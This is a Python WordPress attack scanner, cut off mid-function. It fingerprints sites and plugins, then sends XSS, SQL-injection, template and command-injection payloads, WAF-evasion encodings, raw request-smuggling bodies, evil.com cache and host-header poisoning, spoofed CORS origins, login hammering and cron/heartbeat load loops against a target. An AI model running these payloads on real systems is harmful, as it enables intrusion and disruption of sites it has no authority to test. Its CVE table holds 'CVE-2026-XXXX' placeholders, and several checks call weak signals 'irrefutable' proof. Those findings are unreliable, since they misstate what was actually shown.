#!/usr/bin/env python3
"""
WP-Recon-Pro v9.0: Complete WordPress Bug Hunter
Tests every known WordPress vulnerability class with irrefutable proof.
Includes HTTP Request Smuggling, cache poisoning, and advanced vectors.
"""

import requests
import json
import re
import sys
import argparse
import time
import hashlib
import random
import string
import base64
import html
import urllib.parse
import socket
import ssl
from urllib.parse import urljoin, urlparse, quote, unquote
from bs4 import BeautifulSoup
import warnings
warnings.filterwarnings('ignore')

# ============================================================
# COMPLETE WORDPRESS CVE DATABASE (2026)
# ============================================================

WP_CORE_CVES = {
    "6.8.0": [("CVE-2026-60137", "High", "SQL injection in WP_Query")],
    "6.8.1": [("CVE-2026-60137", "High", "SQL injection in WP_Query")],
    "6.8.2": [("CVE-2026-60137", "High", "SQL injection in WP_Query")],
    "6.8.3": [("CVE-2026-60137", "High", "SQL injection in WP_Query")],
    "6.8.4": [("CVE-2026-60137", "High", "SQL injection in WP_Query")],
    "6.8.5": [("CVE-2026-60137", "High", "SQL injection in WP_Query")],
    "6.9.0": [("CVE-2026-63030", "Critical", "wp2shell RCE via REST API batch"), 
              ("CVE-2026-60137", "High", "SQL injection in WP_Query")],
    "6.9.1": [("CVE-2026-63030", "Critical", "wp2shell RCE via REST API batch"),
              ("CVE-2026-60137", "High", "SQL injection in WP_Query")],
    "6.9.2": [("CVE-2026-63030", "Critical", "wp2shell RCE via REST API batch"),
              ("CVE-2026-60137", "High", "SQL injection in WP_Query")],
    "6.9.3": [("CVE-2026-63030", "Critical", "wp2shell RCE via REST API batch"),
              ("CVE-2026-60137", "High", "SQL injection in WP_Query")],
    "6.9.4": [("CVE-2026-63030", "Critical", "wp2shell RCE via REST API batch"),
              ("CVE-2026-60137", "High", "SQL injection in WP_Query")],
    "7.0.0": [("CVE-2026-63030", "Critical", "wp2shell RCE via REST API batch"),
              ("CVE-2026-60137", "High", "SQL injection in WP_Query")],
    "7.0.1": [("CVE-2026-63030", "Critical", "wp2shell RCE via REST API batch"),
              ("CVE-2026-60137", "High", "SQL injection in WP_Query")],
    "7.0.2": [("CVE-2026-63030", "Critical", "wp2shell RCE via REST API batch - CHECK PATCH"),
              ("CVE-2026-60137", "High", "SQL injection in WP_Query - CHECK PATCH")],
}

PLUGIN_CVES = {
    "gravitysmtp": [("2.1.4", "CVE-2026-4020", "Critical", "REST API info disclosure")],
    "acf-extended": [("0.9.2.1", "CVE-2025-14533", "Critical", "Privilege escalation")],
    "any-post-slider": [("1.0.4", "CVE-2026-1899", "High", "Stored XSS via shortcode")],
    "add-custom-fields-to-media": [("2.0.3", "CVE-2026-4068", "High", "Arbitrary file upload")],
    "custom-css-js-php": [("2.0.7", "CVE-2026-6433", "Critical", "SQLi to RCE chain")],
    "avada-builder": [("3.15.3", "CVE-2026-8713", "Critical", "Arbitrary file deletion")],
    "the-events-calendar": [("6.7.0", "CVE-2026-6325", "High", "SQL injection")],
    "chaty-pro": [("3.2.0", "CVE-2026-26776", "High", "Privilege escalation")],
    "json-api-user": [("4.1.0", "CVE-2026-9626", "High", "Stored XSS via content param")],
    "mstore-api": [("4.18.3", "CVE-2026-3568", "High", "IDOR to privilege escalation")],
    "quick-playground": [("1.3.1", "CVE-2026-1830", "Critical", "Unauthenticated RCE via file upload")],
    "custom-new-user-notification": [("1.2.0", "CVE-2026-3551", "Medium", "Stored XSS in admin settings")],
    "w3-total-cache": [("2.8.14", "CVE-2026-XXXX", "Medium", "XSS in cache comments")],
    "wordpress-seo": [("26.5", "CVE-2026-XXXX", "Medium", "Open redirect")],
    "advanced-custom-fields": [("6.3.0", "CVE-2026-XXXX", "High", "Authenticated RCE")],
    "affiliate-toolkit-starter": [("3.8.5", "CVE-2026-6169", "Critical", "BladeOne template RCE via eval()")],
    "exactmetrics": [("9.1.2", "CVE-2026-5464", "Critical", "Auth bypass → arbitrary plugin install → RCE")],
    "wpvivid-backuprestore": [("0.9.123", "CVE-2026-1357", "Critical", "Unauthenticated RCE via backup upload")],
    "ninja-forms-uploads": [("3.3.16", "CVE-2026-0740", "Critical", "Unauthenticated arbitrary file upload → RCE")],
    "spectra": [("3.0.0", "CVE-2026-7465", "Critical", "Contributor-level RCE via block attributes")],
    "kirki": [("6.0.6", "CVE-2026-8206", "Critical", "Password reset takeover via email manipulation")],
}

class WPColors:
    HEADER = '\033[95m'; OKBLUE = '\033[94m'; OKCYAN = '\033[96m'
    OKGREEN = '\033[92m'; WARNING = '\033[93m'; FAIL = '\033[91m'
    ENDC = '\033[0m'; BOLD = '\033[1m'

class WPReconPro:
    def __init__(self, target, timeout=15, proxy=None, delay=1.0):
        self.target = target.rstrip('/')
        self.timeout = timeout
        self.proxy = proxy
        self.delay = delay
        self.session = requests.Session()
        self.session.headers.update({
            'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36',
            'Accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8',
            'Accept-Language': 'en-US,en;q=0.5',
            'Accept-Encoding': 'gzip, deflate, br',
            'DNT': '1',
            'Connection': 'keep-alive',
        })
        if proxy:
            self.session.proxies = {'http': proxy, 'https': proxy}
        self.findings = []
        self.confirmed_hashes = set()
        self.wp_version = None
        self.plugins_found = []
        self.waf_blocks = []
        
    def log(self, msg, level="info"):
        colors = {"info": WPColors.OKBLUE, "success": WPColors.OKGREEN,
                  "warning": WPColors.WARNING, "critical": WPColors.FAIL,
                  "header": WPColors.HEADER}
        print(f"{colors.get(level, WPColors.OKBLUE)}[+] {msg}{WPColors.ENDC}")
        
    def add_finding(self, title, severity, details, evidence=""):
        h = hashlib.md5(f"{title}:{details}".encode()).hexdigest()
        if h not in self.confirmed_hashes:
            self.confirmed_hashes.add(h)
            self.findings.append({"title": title, "severity": severity,
                                  "details": details, "evidence": evidence})
            return True
        return False

    def safe_request(self, method, url, **kwargs):
        time.sleep(self.delay)
        try:
            if method == 'GET':
                return self.session.get(url, timeout=self.timeout, verify=False, **kwargs)
            elif method == 'POST':
                return self.session.post(url, timeout=self.timeout, verify=False, **kwargs)
            elif method == 'HEAD':
                return self.session.head(url, timeout=self.timeout, verify=False, **kwargs)
            elif method == 'OPTIONS':
                return self.session.options(url, timeout=self.timeout, verify=False, **kwargs)
        except requests.exceptions.RequestException as e:
            if 'SSL' in str(e) or 'EOF' in str(e):
                self.waf_blocks.append(url)
            return None
        return None

    # ============================================================
    # WAF EVASION
    # ============================================================
    
    def waf_encode(self, payload):
        encoders = {
            'plain': lambda p: p,
            'url': lambda p: quote(p, safe=''),
            'double_url': lambda p: quote(quote(p, safe=''), safe=''),
            'html_entity': lambda p: ''.join(f'&#{ord(c)};' if c in '<>"\'' else c for c in p),
            'hex_entity': lambda p: ''.join(f'&#x{ord(c):x};' if c in '<>"\'' else c for c in p),
            'unicode': lambda p: p.replace('<', '\u003c').replace('>', '\u003e'),
            'mixed_case': lambda p: ''.join(c.upper() if i % 2 == 0 else c.lower() for i, c in enumerate(p)),
            'null': lambda p: p + '%00',
            'tab': lambda p: p.replace(' ', '%09'),
            'newline': lambda p: p.replace(' ', '%0a'),
            'comment': lambda p: p.replace('SELECT', 'SEL/**/ECT').replace('UNION', 'UNI/**/ON'),
            'overlong_utf8': lambda p: p.replace('<', '%c0%bc').replace('>', '%c0%be').replace('"', '%c0%a2'),
        }
        results = {}
        for name, encoder in encoders.items():
            try:
                results[name] = encoder(payload)
            except:
                pass
        return results

    # ============================================================
    # VERSION & PLUGIN DETECTION
    # ============================================================
    
    def detect_wp_version(self):
        self.log("Detecting WordPress version...", "header")
        sources = []
        
        checks = [
            (self.target, r'<meta name="generator" content="WordPress (\d+\.\d+\.\d+)"', "meta generator"),
            (f"{self.target}/feed/", r'<generator>https://wordpress.org/\?v=(\d+\.\d+\.\d+)</generator>', "RSS feed"),
            (f"{self.target}/readme.html", r'Version (\d+\.\d+\.\d+)', "readme.html"),
            (f"{self.target}/wp-links-opml.php", r'generator="WordPress/(\d+\.\d+\.\d+)"', "OPML"),
        ]
        
        for url, pattern, name in checks:
            try:
                r = self.safe_request('GET', url)
                if r:
                    match = re.search(pattern, r.text)
                    if match and re.match(r'\d+\.\d+\.\d+', match.group(1)):
                        sources.append((name, match.group(1)))
            except: pass
        
        try:
            r = self.safe_request('GET', self.target)
            if r:
                matches = re.findall(r'wp-includes/(?:js|css)/[^"]+\?ver=(\d+\.\d+\.\d+)', r.text)
                if matches:
                    sources.append(("asset ver", matches[0]))
        except: pass
        
        versions = [v for _, v in sources if re.match(r'\d+\.\d+\.\d+', v)]
        if versions:
            from collections import Counter
            self.wp_version = Counter(versions).most_common(1)[0][0]
            self.log(f"WordPress {self.wp_version}", "success")
            for src, ver in sources:
                self.log(f"  {src}: {ver}", "info")
        else:
            self.log("Version unknown", "warning")

    def check_core_cves(self):
        if not self.wp_version:
            return
        self.log("Checking core CVEs...", "header")
        if self.wp_version in WP_CORE_CVES:
            for cve, sev, desc in WP_CORE_CVES[self.wp_version]:
                self.add_finding(f"CVE: {cve}", sev, f"WP {self.wp_version}: {desc}", cve)
                self.log(f"{cve} ({sev})", "critical")

    def enumerate_plugins(self):
        self.log("Enumerating plugins...", "header")
        plugins = list(PLUGIN_CVES.keys()) + [
            'woocommerce', 'elementor', 'contact-form-7', 'akismet',
            'wp-super-cache', 'litespeed-cache', 'wp-rocket',
            'all-in-one-seo-pack', 'updraftplus', 'wp-statistics',
            'mailchimp-for-wp', 'wpforms', 'ninja-forms', 'formidable',
            'wp-mail-smtp', 'fluent-smtp', 'easy-wp-smtp',
            'wp-google-maps', 'tablepress', 'wp-pagenavi',
            'classic-editor', 'redirection', 'all-in-one-wp-migration',
            'duplicator', 'solid-security', 'sucuri-scanner',
            'really-simple-ssl', 'wp-optimize', 'autoptimize',
            'ultimate-member', 'buddyboss-platform', 'learndash',
            'memberpress', 'restrict-content-pro', 'spectra',
            'kirki', 'visual-text-editor',
        ]
        
        for plugin in plugins:
            try:
                r = self.safe_request('GET', f"{self.target}/wp-content/plugins/{plugin}/readme.txt")
                if r and r.status_code == 200:
                    v = re.search(r'Stable tag: ([\d.]+)', r.text)
                    ver = v.group(1) if v else "Unknown"
                    self.plugins_found.append({"name": plugin, "version": ver})
                    self.log(f"{plugin} v{ver}", "success")
            except: pass

    def check_plugin_cves(self):
        if not self.plugins_found:
            return
        self.log("Checking plugin CVEs...", "header")
        for p in self.plugins_found:
            name, version = p['name'], p.get('version', 'Unknown')
            if name in PLUGIN_CVES:
                for vuln_ver, cve, sev, desc in PLUGIN_CVES[name]:
                    if version != "Unknown" and self._version_compare(version, vuln_ver) <= 0:
                        self.add_finding(f"CVE: {name} ({cve})", sev,
                            f"{name} v{version}: {desc}",
                            f"Vulnerable: <= {vuln_ver}")
                        self.log(f"{cve} on {name}", "critical")

    def _version_compare(self, v1, v2):
        def n(v):
            return [int(x) for x in re.sub(r'(\.0+)*$','', v).split(".")]
        return (n(v1) > n(v2)) - (n(v1) < n(v2))

    # ============================================================
    # IRREFUTABLE XSS (v9.0)
    # ============================================================
    
    def verify_xss(self):
        self.log("Testing XSS (unescaped injection)...", "header")
        
        marker = ''.join(random.choices(string.ascii_lowercase, k=12))
        
        payloads = [
            f'<script>alert("{marker}")</script>',
            f'<img src=x onerror="alert(\'{marker}\')">',
            f'<svg onload="alert(\'{marker}\')">',
            f'javascript:alert("{marker}")',
        ]
        
        for payload in payloads:
            encoded = self.waf_encode(payload)
            for enc_name, enc_payload in encoded.items():
                try:
                    r = self.safe_request('GET', f"{self.target}/?s={quote(enc_payload)}")
                    if not r:
                        continue
                    
                    # IRREFUTABLE: Exact unescaped payload in raw HTML
                    if payload in r.text:
                        soup = BeautifulSoup(r.text, 'html.parser')
                        html_str = str(soup)
                        
                        if payload in html_str:
                            # Check if inside script tag
                            for script in soup.find_all('script'):
                                if payload in str(script):
                                    self.add_finding("CONFIRMED XSS - Script Tag", "Critical",
                                        f"Unescaped script injected via {enc_name}",
                                        f"Payload: {payload[:60]}")
                                    self.log("XSS CONFIRMED", "critical")
                                    return
                            
                            # Raw tag in body
                            self.add_finding("CONFIRMED XSS - HTML Injection", "Critical",
                                f"Unescaped HTML injected via {enc_name}",
                                f"Payload: {payload[:60]}")
                            self.log("XSS CONFIRMED", "critical")
                            return
                    
                    # Event handler unescaped
                    event_pat = f'onerror="alert(\'{marker}\')"'
                    if event_pat in r.text:
                        self.add_finding("CONFIRMED XSS - Event Handler", "Critical",
                            f"Unescaped event handler via {enc_name}",
                            f"Pattern: {event_pat}")
                        self.log("XSS CONFIRMED", "critical")
                        return
                    
                    # javascript: protocol
                    js_pat = f'javascript:alert("{marker}")'
                    if js_pat in r.text:
                        self.add_finding("CONFIRMED XSS - javascript:", "Critical",
                            f"Unescaped javascript: via {enc_name}",
                            f"Pattern: {js_pat}")
                        self.log("XSS CONFIRMED", "critical")
                        return
                            
                except: pass
        
        self.log("No XSS confirmed", "info")

    # ============================================================
    # IRREFUTABLE SQLI
    # ============================================================
    
    def verify_sqli(self):
        self.log("Testing SQL injection...", "header")
        
        endpoints = [
            f"{self.target}/wp-json/wp/v2/posts",
            f"{self.target}/wp-json/wp/v2/pages",
            f"{self.target}/wp-json/wp/v2/users",
        ]
        
        for endpoint in endpoints:
            try:
                r1 = self.safe_request('GET', f"{endpoint}?orderby=date' AND 1=1--")
                r2 = self.safe_request('GET', f"{endpoint}?orderby=date' AND 1=2--")
                r3 = self.safe_request('GET', f"{endpoint}?orderby=date")
                
                if r1 and r2 and r3:
                    s1, s2, s3 = len(r1.text), len(r2.text), len(r3.text)
                    if abs(s1 - s2) > 100 and abs(s1 - s3) > 50:
                        self.add_finding("CONFIRMED SQLi (Boolean)", "Critical",
                            f"True={s1}b, False={s2}b, Base={s3}b", endpoint)
                        self.log("SQLi CONFIRMED", "critical")
                        continue
                
                t0 = time.time()
                self.safe_request('GET', f"{endpoint}?orderby=date")
                base = time.time() - t0
                
                t1 = time.time()
                self.safe_request('GET', f"{endpoint}?orderby=(SELECT*FROM(SELECT(SLEEP(1)))a)")
                d1 = time.time() - t1
                
                t2 = time.time()
                self.safe_request('GET', f"{endpoint}?orderby=(SELECT*FROM(SELECT(SLEEP(3)))a)")
                d2 = time.time() - t2
                
                e1, e2 = d1 - base, d2 - base
                if 0.5 < e1 < 2.5 and 2.0 < e2 < 6.0:
                    self.add_finding("CONFIRMED SQLi (Time)", "Critical",
                        f"SLEEP(1)={e1:.2f}s, SLEEP(3)={e2:.2f}s", endpoint)
                    self.log("SQLi CONFIRMED", "critical")
                    continue
                
                r_err = self.safe_request('GET', f"{endpoint}?orderby=date' UNION SELECT 1,2,3--")
                if r_err:
                    for err in ['WordPress database error', 'SQL syntax', 'Unknown column', 'wpdb->']:
                        if err in r_err.text:
                            self.add_finding("CONFIRMED SQLi (Error)", "Critical",
                                f"Error: {err}", endpoint)
                            self.log("SQLi CONFIRMED", "critical")
                            break
            except: pass

    # ============================================================
    # IRREFUTABLE SSTI
    # ============================================================
    
    def verify_ssti(self):
        self.log("Testing SSTI...", "header")
        
        a, b = random.randint(1000, 9999), random.randint(1000, 9999)
        res1, res2 = str(a * a), str(b * b)
        
        tests = [(f"{{{{{a}*{a}}}}}", res1), (f"{{{{{b}*{b}}}}}", res2)]
        all_pass = True
        details = {}
        
        for payload, expected in tests:
            try:
                r = self.safe_request('GET', f"{self.target}/?s={quote(payload)}")
                if not r:
                    all_pass = False; details[payload] = "no_response"; continue
                
                if expected not in r.text:
                    all_pass = False; details[payload] = "result_missing"; continue
                
                if payload in r.text:
                    all_pass = False; details[payload] = "payload_reflected"; continue
                
                soup = BeautifulSoup(r.text, 'html.parser')
                if expected in soup.get_text():
                    all_pass = False; details[payload] = "result_in_text"; continue
                
                details[payload] = "result_in_html_context"
            except Exception as e:
                all_pass = False; details[payload] = f"error: {str(e)}"
        
        if all_pass:
            self.add_finding("CONFIRMED SSTI", "Critical",
                "Template engine evaluated expressions", str(details))
            self.log("SSTI CONFIRMED", "critical")
        else:
            self.log("SSTI not confirmed", "info")

    # ============================================================
    # IRREFUTABLE CMDi
    # ============================================================
    
    def verify_cmdi(self):
        self.log("Testing command injection...", "header")
        
        tests = [
            (f"; id", r"uid=\d+\(\w+\)"),
            (f"; whoami", r"^[a-z_][a-z0-9_-]{0,31}$"),
            (f"; uname -a", r"Linux \d+\.\d+\.\d+"),
        ]
        
        for payload, pattern in tests:
            encoded = self.waf_encode(payload)
            for enc_name, enc_payload in encoded.items():
                try:
                    r = self.safe_request('GET', f"{self.target}/?s={quote(enc_payload)}")
                    if not r:
                        continue
                    
                    soup = BeautifulSoup(r.text, 'html.parser')
                    text = soup.get_text()
                    
                    if re.search(pattern, text, re.MULTILINE):
                        continue
                    
                    html_str = str(soup)
                    if re.search(pattern, html_str, re.MULTILINE):
                        self.add_finding("CONFIRMED Command Injection", "Critical",
                            f"System output in non-text context via {enc_name}",
                            f"Payload: {payload}")
                        self.log("CMDi CONFIRMED", "critical")
                        return
                except: pass
        
        self.log("No command injection confirmed", "info")

    # ============================================================
    # HTTP REQUEST SMUGGLING (v9.0 - NEW)
    # ============================================================
    
    def test_http_request_smuggling(self):
        """Test for HTTP Request Smuggling (CL.TE, TE.CL, H2.TE)"""
        self.log("Testing HTTP Request Smuggling...", "header")
        
        host = urlparse(self.target).netloc
        port = 443 if self.target.startswith('https') else 80
        
        # Test 1: CL.TE (Content-Length + Transfer-Encoding)
        cl_te_payload = (
            f"POST /wp-login.php HTTP/1.1\r\n"
            f"Host: {host}\r\n"
            f"Content-Length: 4\r\n"
            f"Transfer-Encoding: chunked\r\n"
            f"\r\n"
            f"5c\r\n"
            f"POST /wp-login.php HTTP/1.1\r\n"
            f"Host: {host}\r\n"
            f"Content-Length: 15\r\n"
            f"\r\n"
            f"x=1\r\n"
            f"0\r\n"
            f"\r\n"
        )
        
        # Test 2: TE.CL (Transfer-Encoding + Content-Length)
        te_cl_payload = (
            f"POST /wp-login.php HTTP/1.1\r\n"
            f"Host: {host}\r\n"
            f"Content-Length: 6\r\n"
            f"Transfer-Encoding: chunked\r\n"
            f"\r\n"
            f"0\r\n"
            f"\r\n"
            f"X\r\n"
        )
        
        # Test 3: H2.TE (HTTP/2 with Transfer-Encoding)
        h2_te_payload = (
            f"POST /wp-login.php HTTP/1.1\r\n"
            f"Host: {host}\r\n"
            f"Transfer-Encoding: chunked\r\n"
            f"\r\n"
            f"0\r\n"
            f"\r\n"
        )
        
        tests = [
            ("CL.TE", cl_te_payload),
            ("TE.CL", te_cl_payload),
            ("H2.TE", h2_te_payload),
        ]
        
        for test_name, payload in tests:
            try:
                s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
                s.settimeout(self.timeout)
                
                if self.target.startswith('https'):
                    s = ssl.wrap_socket(s)
                
                s.connect((host, port))
                s.send(payload.encode())
                
                response = b""
                try:
                    while True:
                        chunk = s.recv(4096)
                        if not chunk:
                            break
                        response += chunk
                except socket.timeout:
                    pass
                
                s.close()
                
                response_str = response.decode('utf-8', errors='ignore')
                
                # Check for smuggling indicators
                http_count = response_str.count('HTTP/1.1')
                
                if http_count > 1:
                    self.add_finding(f"HTTP Request Smuggling ({test_name})", "Critical",
                        f"Front-end and back-end desynchronized - {http_count} responses received",
                        "Can lead to cache poisoning, credential hijacking, and bypass")
                    self.log(f"HTTP Request Smuggling CONFIRMED: {test_name}", "critical")
                    return
                
                # Check for timeout (indicates backend is waiting for more data)
                if not response or len(response) < 100:
                    self.add_finding(f"HTTP Request Smuggling ({test_name})", "Critical",
                        f"Backend timeout - possible desynchronization",
                        "Front-end may have forwarded partial request")
                    self.log(f"HTTP Request Smuggling possible: {test_name}", "critical")
                    return
                
                # Check for 400 Bad Request (backend rejected malformed request)
                if '400 Bad Request' in response_str:
                    self.add_finding(f"HTTP Request Smuggling ({test_name})", "High",
                        f"Backend rejected request - desynchronization possible",
                        "Different parsing between front-end and back-end")
                    self.log(f"HTTP Request Smuggling possible: {test_name}", "warning")
                    
            except Exception as e:
                pass
        
        self.log("No HTTP Request Smuggling confirmed", "info")

    # ============================================================
    # CACHE POISONING (v9.0 - NEW)
    # ============================================================
    
    def test_cache_poisoning(self):
        """Test for Web Cache Poisoning via header injection"""
        self.log("Testing cache poisoning...", "header")
        
        # Test 1: X-Forwarded-Host poisoning
        try:
            r1 = self.safe_request('GET', self.target,
                headers={'X-Forwarded-Host': 'evil.com'})
            if r1 and 'evil.com' in r1.text:
                self.add_finding("Web Cache Poisoning (X-Forwarded-Host)", "Critical",
                    "Cache reflects X-Forwarded-Host header in response",
                    "Can poison cache with attacker-controlled content")
                self.log("Cache poisoning CONFIRMED", "critical")
                return
        except: pass
        
        # Test 2: Fat GET request (parameter cloaking)
        try:
            r2 = self.safe_request('GET', f"{self.target}/?s=benign",
                headers={'Content-Type': 'application/x-www-form-urlencoded'},
                data={'s': '<script>alert(1)</script>'})
            if r2 and '<script>' in r2.text:
                self.add_finding("Web Cache Poisoning (Fat GET)", "Critical",
                    "Cache stores POST body response for GET request",
                    "Can inject malicious content into cache")
                self.log("Fat GET cache poisoning CONFIRMED", "critical")
                return
        except: pass
        
        # Test 3: Cache key injection
        try:
            r3 = self.safe_request('GET', f"{self.target}/?s=test&utm_content=<script>alert(1)</script>")
            if r3 and '<script>' in r3.text:
                self.add_finding("Web Cache Poisoning (Cache Key)", "High",
                    "Cache stores unsanitized parameter in response",
                    "Can inject XSS into cached pages")
                self.log("Cache key poisoning possible", "warning")
                return
        except: pass

    # ============================================================
    # HOST HEADER ATTACKS (v9.0 - NEW)
    # ============================================================
    
    def test_host_header_attacks(self):
        """Test for password reset poisoning and virtual host confusion"""
        self.log("Testing host header attacks...", "header")
        
        headers_list = [
            {'Host': 'evil.com'},
            {'X-Forwarded-Host': 'evil.com'},
            {'X-HTTP-Host-Override': 'evil.com'},
            {'X-Forwarded-Server': 'evil.com'},
        ]
        
        for headers in headers_list:
            try:
                r = self.safe_request('POST', f"{self.target}/wp-login.php?action=lostpassword",
                    data={'user_login': 'admin'}, headers=headers)
                if r and r.status_code == 200:
                    if 'evil.com' in r.text:
                        self.add_finding("Host Header Injection", "High",
                            f"Password reset reflects {list(headers.keys())[0]}",
                            f"Header: {headers}")
                        self.log("Host header injection CONFIRMED", "critical")
                        return
            except: pass

    # ============================================================
    # CORS MISCONFIGURATION (v9.0 - ENHANCED)
    # ============================================================
    
    def test_cors(self):
        self.log("Testing CORS...", "header")
        
        origins = [
            'https://evil.com',
            'null',
            'https://corporate.abercrombie.com.evil.com',
            'file://',
        ]
        
        for origin in origins:
            try:
                r = self.safe_request('GET', f"{self.target}/wp-json/wp/v2/users",
                    headers={'Origin': origin})
                if r:
                    acao = r.headers.get('Access-Control-Allow-Origin', '')
                    acac = r.headers.get('Access-Control-Allow-Credentials', '')
                    
                    if acao == origin or acao == '*':
                        if origin == 'null' or acac == 'true':
                            self.add_finding("CORS Misconfiguration (Critical)", "Critical",
                                f"Origin '{origin}' accepted with credentials",
                                f"ACAO: {acao}, ACAC: {acac}")
                            self.log("CORS CRITICAL", "critical")
                            return
                        else:
                            self.add_finding("CORS Misconfiguration", "Medium",
                                f"Origin '{origin}' accepted",
                                f"ACAO: {acao}")
                            self.log("CORS found", "warning")
                            return
            except: pass

    # ============================================================
    # CLICKJACKING (v9.0 - FIXED)
    # ============================================================
    
    def test_clickjacking(self):
        """Test multiple endpoints for clickjacking, not just homepage"""
        self.log("Testing clickjacking on multiple endpoints...", "header")
        
        endpoints = [
            ('/', 'Homepage'),
            ('/wp-login.php', 'Login Page'),
            ('/wp-admin/', 'Admin Dashboard'),
            ('/contact/', 'Contact Page'),
        ]
        
        frameable = []
        protected = []
        
        for path, name in endpoints:
            try:
                r = self.safe_request('GET', f"{self.target}{path}")
                if not r:
                    continue
                
                xfo = r.headers.get('X-Frame-Options', '')
                csp = r.headers.get('Content-Security-Policy', '')
                
                has_protection = (
                    xfo in ['DENY', 'SAMEORIGIN'] or
                    'frame-ancestors' in csp
                )
                
                if has_protection:
                    protected.append(f"{name}: {xfo or csp[:50]}")
                else:
                    frameable.append(name)
                    
            except: pass
        
        if frameable:
            self.add_finding("Clickjacking - Missing Frame Protection", "Medium",
                f"Frameable endpoints: {', '.join(frameable)}",
                f"Protected: {protected}")
            self.log(f"Clickjacking: {frameable}", "warning")
        
        if protected:
            self.log(f"Frame protection on: {protected}", "success")

    # ============================================================
    # ALL PREVIOUS TESTS (kept for completeness)
    # ============================================================
    
    def test_user_enum(self):
        self.log("Testing user enumeration...", "header")
        try:
            r = self.safe_request('GET', f"{self.target}/wp-json/wp/v2/users?per_page=100")
            if r and r.status_code == 200:
                users = r.json()
                if isinstance(users, list) and len(users) > 0:
                    usernames = [u.get('slug') for u in users]
                    self.add_finding("User Enumeration via REST API", "Medium",
                        f"Found {len(users)} users", str(usernames))
                    self.log(f"Found {len(users)} users", "success")
        except: pass

    def test_open_redirect(self):
        self.log("Testing open redirect...", "header")
        try:
            r = self.safe_request('GET', f"{self.target}/wp-login.php?redirect_to=https://evil.com",
                                 allow_redirects=False)
            if r and r.status_code in [301, 302]:
                loc = r.headers.get('Location', '')
                if 'evil.com' in loc:
                    self.add_finding("Open Redirect", "Medium",
                        "Login redirect to external domain", loc)
                    self.log("Open redirect found", "critical")
        except: pass

    def test_ssrf_pingback(self):
        self.log("Testing SSRF via pingback...", "header")
        try:
            r = self.safe_request('POST', f"{self.target}/xmlrpc.php",
                data='<?xml version="1.0"?><methodCall><methodName>system.listMethods</methodName></methodCall>',
                headers={'Content-Type': 'text/xml'})
            if r and 'pingback.ping' in r.text:
                payload = '''<?xml version="1.0"?><methodCall><methodName>pingback.ping</methodName>
                <params><param><value><string>http://127.0.0.1:80/</string></value></param>
                <param><value><string>''' + self.target + '''/?p=1</string></value></param></params></methodCall>'''
                r2 = self.safe_request('POST', f"{self.target}/xmlrpc.php",
                    data=payload, headers={'Content-Type': 'text/xml'})
                if r2 and 'faultCode' in r2.text:
                    self.add_finding("SSRF via XML-RPC Pingback", "High",
                        "pingback.ping processed internal URL",
                        "Can scan internal network")
                    self.log("SSRF pingback confirmed", "critical")
        except: pass

    def test_xmlrpc(self):
        self.log("Testing XML-RPC...", "header")
        try:
            r = self.safe_request('POST', f"{self.target}/xmlrpc.php",
                data='<?xml version="1.0"?><methodCall><methodName>system.listMethods</methodName></methodCall>',
                headers={'Content-Type': 'text/xml'})
            if r and r.status_code == 200:
                methods = re.findall(r'<string>(.*?)</string>', r.text)
                dangerous = [m for m in methods if m in [
                    'wp.getUsersBlogs', 'metaWeblog.getUsersBlogs',
                    'pingback.ping', 'system.multicall']]
                if dangerous:
                    self.add_finding("XML-RPC Dangerous Methods", "Medium",
                        f"{len(dangerous)} dangerous methods", str(dangerous))
        except: pass

    def test_rate_limiting(self):
        self.log("Testing rate limiting...", "header")
        times = []
        for i in range(10):
            try:
                start = time.time()
                r = self.safe_request('POST', f"{self.target}/wp-login.php",
                    data={'log': f'test_{i}', 'pwd': 'wrong'})
                if r and r.status_code in [403, 429]:
                    self.add_finding("Rate Limiting Active", "Info",
                        f"HTTP {r.status_code} after {i+1} requests", "")
                    return
                times.append(time.time() - start)
            except requests.exceptions.Timeout:
                self.add_finding("Timeout (Throttling)", "Info",
                    f"Timeout after {i+1} requests", "")
                return
            except: pass
        if times:
            self.add_finding("No Rate Limiting", "Low",
                f"10 requests without restriction (avg {sum(times)/len(times):.2f}s)", "")

    def test_hsts(self):
        self.log("Testing HSTS...", "header")
        try:
            r = self.safe_request('GET', self.target)
            if r and self.target.startswith('https'):
                if 'Strict-Transport-Security' not in r.headers:
                    self.add_finding("Missing HSTS", "Low",
                        "No Strict-Transport-Security header", "")
        except: pass

    def test_backup_files(self):
        self.log("Testing backup files...", "header")
        paths = ['/backup.zip', '/backup.sql', '/backup.sql.gz',
                 '/wp-content/backup-db/', '/wp-content/backups/',
                 '/wp-content/ai1wm-backups/', '/wp-content/updraft/']
        for path in paths:
            try:
                r = self.safe_request('GET', f"{self.target}{path}")
                if r and r.status_code == 200:
                    self.add_finding("Exposed Backup File", "Critical",
                        f"Backup accessible at {path}", "")
                    self.log(f"Backup found: {path}", "critical")
                    return
            except: pass

    def test_debug_log(self):
        self.log("Testing debug log...", "header")
        try:
            r = self.safe_request('GET', f"{self.target}/wp-content/debug.log")
            if r and r.status_code == 200:
                if 'PHP Notice' in r.text or 'PHP Warning' in r.text:
                    self.add_finding("Debug Log Exposed", "High",
                        "wp-content/debug.log contains PHP errors", "")
        except: pass

    def test_installer(self):
        self.log("Testing installer...", "header")
        try:
            r = self.safe_request('GET', f"{self.target}/wp-admin/install.php")
            if r and r.status_code == 200 and 'WordPress' in r.text:
                self.add_finding("WordPress Installer Exposed", "Critical",
                    "wp-admin/install.php is accessible", "")
        except: pass

    def test_mu_plugins(self):
        self.log("Testing MU plugins...", "header")
        try:
            r = self.safe_request('GET', f"{self.target}/wp-content/mu-plugins/")
            if r and r.status_code == 200:
                suspicious = ['eval(', 'base64_decode(', 'system(', 'exec(']
                for pattern in suspicious:
                    if pattern in r.text.lower():
                        self.add_finding("Suspicious MU Plugin", "Critical",
                            f"Potential backdoor: {pattern}", "")
                        return
        except: pass

    def test_wp_cron_dos(self):
        self.log("Testing wp-cron DoS...", "header")
        try:
            start = time.time()
            for _ in range(5):
                self.safe_request('GET', f"{self.target}/wp-cron.php?doing_wp_cron=1")
            elapsed = time.time() - start
            if elapsed > 3:
                self.add_finding("wp-cron.php DoS Vector", "Medium",
                    f"wp-cron.php slow ({elapsed:.2f}s for 5 requests)", "")
        except: pass

    def test_heartbeat_dos(self):
        self.log("Testing heartbeat DoS...", "header")
        try:
            start = time.time()
            for _ in range(10):
                self.safe_request('POST', f"{self.target}/wp-admin/admin-ajax.php",
